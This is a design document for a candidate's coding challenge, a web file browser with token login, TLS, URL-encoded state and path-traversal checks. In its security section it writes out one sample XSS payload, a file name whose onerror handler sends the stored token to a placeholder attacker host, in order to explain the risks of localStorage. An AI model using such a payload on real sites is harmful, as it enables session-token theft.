# What
This request for discussion is a design document for Khang V. Tran's technical challenge
# Why
As a candidate for the position of Full Stack Software Engineer, one must fulfill the challenge of building a file system that satisfies a set of functional and on functional requirements.
This document serves as a design doc

### Functional Requirements
- Users should be able to log in and get authenticated with an API
- Users should be able to log out
- Users should be able to see the directory and contents (file names, types)
- users should be able to click on a sub dir and see the refreshed contents.
- Users should be able to filter the contents by file name (substring match). This is done by the client side
- Users should be able to sort the contents based on file name, type, size
- Users should have the clickable breadcrumbs
- The application should be stateful. The state should be encoded in the URL and not lost upon refresh
- The application should display errors and loadings appropriately

###  Non functional requirements
- High Security Posture
    - Authentication
    - **TLS Setup.**  avoid plain-text connections**.**
    - Protect against common web security vuln
- The contents should be readable


# Details

## UX

### User stories
The user accesses the application through web browsers at localhost:3000 and lands in the login page

![landingpage.jpg](landingpage.jpg)

After logging in, the user lands at the root directory of the file system. In this project, the root directory is the root of the repo
![root.jpg](root.jpg)

When the user clicks a directory:
- The application updates the URL to include the new path
- The frontend fetches directory contents from the backend
- The UI renders the new directory contents
- The breadcrumb is updated to reflect the current path

The user can filter files by entering a substring (e.g., "file") and sort by attributes (name, type, or size) by clicking the corresponding column headers.
When a sort option is selected:
- The sorting order toggles between ascending and descending
- The displayed file list updates accordingly
- The application updates the URL to reflect the current state. Example:
```text
http://localhost:3000/files/web/src/components?filter=file&sort=name&order=asc
```

On page reload:
- The application parses the URL parameters
- Restores the path, filter, and sorting state
- Renders the file list accordingly

![filterAndSort.jpg](filterAndSort.jpg)

The user clicks on the `Sign Out` button, the application opens the sign in page again

![loggedOut.drawio.jpg](loggedOut.drawio.jpg)

In addition, the user can also directly navigate using URL without having to authenticate first. In such case, the user will be prompted to log in
After logging in, the user will land at the directory path together with the state that they request originally.

### URL Navigation and Statefulness
The user can navigate through the file system using the browser URL:
- the user clicks around in the UI, and the URL updates
- the user refreshes the page, and the same state comes back
- the user uses the browser back/forward buttons
- the user pastes a URL into a new tab and lands on the same view
- the user can manually edit the URL and the app attempts to navigate to that state

The application is stateful and no state is loss upon refresh

URL Structure:
- Protocol: https. enforced through TLS
- Base URL: localhost
- Port: 3000 (for react web page) or 8080 (callAPI server directly)
- Route prefix: `/files`
  - Directory path: any directory segments after `/files`
- Queries:
  - filter: string
  - sort: string, one of `name` | `type` | `size`
  - order: string, one of `asc` | `desc`

Format
```text
https://localhost:3000/files/<directory-path>?filter=<filter-string>&sort=<sort-string>&order=<sort-order-string>
```
Example:
```text
https://localhost:3000/files/web/src/test?filter=file&sort=name&order=desc
```

## Special character and URL Encoding
One potential problem that we need to handle is the use of special characters (e.g, "?", "&", "="), which can appear in path or filter.
These character, when being written into the URL can break it. 
Therefore, we need to encode them before writing into the URL, and vice versa, decode them when reading from there.
The tool we can use are encodeURIComponent for path and URLSearchParams for query params.
Example:
```typescript
const directoryPath = "/web/My Files 1";
const filter = "foo & =";
const sort = "name";
const order = "asc";
```
the final encoded URL string should look like
```text
/files/web/My%20Files%201?filter=foo+%26+%3D&sort=name&order=asc
```
And after that, we set the encoded url to the browser (read more: useNavigate)

Previously, we have discussed the URL being stateful.
Now, regarding url encoding/decoding, the concern is users often entering regular non encoded texts. For these, the browser should by default encode them.
However, the application must decode it properly to process the logic

## API
#### **Path: /api/login**
http method: POST

This API expects username and password string. Upon receiving the request, it will hash the password, check it against the map between username and hashed password in memory.
If the hashed password matches, the API will generate a token and associate that token to the username and save it into memory. This Token will be returned to the api callers.
```go
type LoginRequest struct {
    Username string `json:"username,omitempty"`
	Password string `json:"password,omitempty"`
}
```

response schema:
```go
type LoginResponse struct {
    Token    string `json:"token,omitempty"`
    Username string `json:"username,omitempty"`
}
```
success response code: 200 OK
missing username or password: 400 Bad Request
invalid credentials: 401 Unauthorized

---
#### **Path: /api/logout**
http method: POST
bearer: contains token
This API will delete the token in memory and effectively end the session for this user.
All subsequents api calls will require creating new session, which means the user will have to log in again.

200: OK
401: Unauthorized. Missing or invalid token

---
#### **Path: /api/files/<directory-path>**
http method: GET 

This API accept the request that carry a token, which will be check against a user in memory.
we set up a hash map to map the access token to the username. if the access token can be found in that hash map, it means the user exists and their credentials has been validate.
After the `access token` is validated, the array of files and directories for the path will be retrieved and responded. 


Format:
```text
https://localhost:8080/api/files/<directory-path>

```

Example:
```text
https://localhost:8080/api/files/web/src/test
```

Bearer: contains token

response schema:
```go
type EntryType string

const (
	EntryTypeFile EntryType = "file"
	EntryTypeDir  EntryType = "dir"
)

type DirectoryEntry struct {
	Name string    `json:"name"`
	Type EntryType `json:"type"`
	Size int64     `json:"size"`
}

type DirectoryResponse struct {
	Name     string           `json:"name"`
	Type     EntryType        `json:"type"`
	Size     int64            `json:"size"`
	Contents []DirectoryEntry `json:"contents"`
}

```
directory returned successfully: 200 OK
missing or invalid token: 401 Unauthorized
valid token but path access not allowed: 403 Forbidden
requested path does not exist: 404 Not Found
malformed path parameter: 400 Bad Request


## Security
- **TLS Version**: The backend API sets up and enforces TLS. This is the tentative set up for TLS with the self-signed certs.
```
http.ListenAndServeTLS(":443", "server.crt", "server.key", mux)
// I use 443 here since it is commonly used to represent https
```
 For quick comparison between 1.2 and 1.3, the latter has lower latency, more modern cipher, more encryption for handshake.
 If a client supports TLS 1.3, Go will automatically use it instead of TLS 1.2.
 HTTP is not served; clients must use HTTPS explicitly.
- **Directory Scope Control (Preventing Path Traversal) **:
To prevent the user to request for a path in the file system that is off the project directory. These measurement will be implemented:
  - Defining the baseDir (the root dir of the project)
  - Normalize the path provide by the user
  - Build the full path (baseDir + normalized path)
  - Resolve the full Path
  - Check whether the path leads out the base dir. Reject it if it is.
- **Password hashing**: tentatively, the implementation will use bcrypt, which is based on Blowfish algorithm
- **Authentication**: the tentative direction is session/token. For this project, we hard code the usernames and password for a number of users. 
The password itself will be hashed and saved into memory. 
  - When a users log in with their credentials (username/password), If the username/password match those in the backend, the backend api generate a token, and then associate it with the username and save it in memory.
  - the token: random strings secured by cryptography. It is random, hard to guess.
  ```token := base64.StdEncoding.EncodeToString(randomBytes(32))```
  - This token will have a TTL (Time to Live)
  - The api then respond to the caller (browser or curl caller). The browser then store it into local storage, in which the token will be persistent even in the event of the page being refreshed.
  - In the subsequent request, the React front end and curl request will assign that token into the bearer and the api will check for it.
    Upon logging out, this username/token will be deleted in memory.
  - Regarding session expiry: in this design, token expired is effectively session expired. If an api request carries an expired token, 
    the backend API will delete that token in memory and respond with code 401 to the caller
    The browser, upon receive code 401, will delete the token in local storage. 
    An approach is to have one short TTL `access token` (15 mins) and a longer TTL `refresh token` (8 hours). 
    If the front end browser receives 401, it will automatically check if the `refresh token` is still valid and if so, send an refresh api call (e.g, /api/auth/refresh), which carries the `refresh token`, the backend will validate that refresh token and issue a new `access token`.
    It goes without saying that when the refresh token itself is also expired, then user need to log out and log back in.
    
  **Design Choice:**
  - In this design, the token is created by the backend API, and then received by the React front end and stored in localstorage.
  The benefit of this design are: the token is deliberately loaded into the header bearer for each subsequent api call. Hence, it removes the threat of CSRF.
  Also, the token is persistent in local storage. Thus, in the event of page refresh, the token would still be there.
  - Trade off: since the token is stored in local storage, any JavaScript running in the page can read it. This is potentially an attack vector for XSS.
  If we have a malicious file name `<img src=x onerror="fetch('https://bad-faith-actors.xxx?token='+localStorage.getItem('token'))">.txt`
  Browser returns it as `{ "name": "<img src=...>" }`
  - Frontend renders, and browser executes it. The token ends up getting stolen.
  **However**, in our application, we do not enable the users to create/modify files. This attack vector is mitigated and the risk is reduced in this scoped project,.
  In addition, regarding XSS from URL or filter input, React escapes special characters like < and > before loading them into the page.
  Hence, the browser sees it as text to display, not code to run. This threat therefore is low risk.

- **CSRF**: This threat is prevented in this design. CSRF is a security vulnerability where the malicious actor manipulates the victim browser into making state changing action on a website where the victim has already been authenticated. 
The attack vector is to exploit automatic browser authorization (e.g, with cookies).
In this design, our authentication mechanism is based on the token being retrieved from local storage and then manually attached into the headers of the request. The attacker can not make the browser automatically do this. Therefore, the CSRF threat is prevented.
- **Token phishing prevention**: all network traffic must be done with https. In addition, the `access tokens` are set up to be short live. Hence, if one them got compromised, the potential damage will be limited.
    
## Privacy
Assuming that privacy here means the data privacy for user, it is ot applicable for the scope of this project


## Proto Specification
Not applicable for the scope of this project


## Scale
Not applicable for the scope of this project
 
## Backward Compatibility
Not applicable for the scope of this project

## Audit Events
Not applicable for the scope of this project

## Observability
Not applicable for the scope of this project

## Product Usage
Not applicable for the scope of this project

## Test Plan
The candidate will create a few unit test for scenarios that make sense. the granularity of these tests is to be determined from the discussion of the candidate and the interviewer team.
The test plan will also assess the error handling for negative cases. The cases include but not limit to:
- url navigation with the wrong API endpoint.
- url navigation with non-existing directory path.
- the request contains invalid query param (e.g, the query contains sorting direction asc/desc but no sorting field).


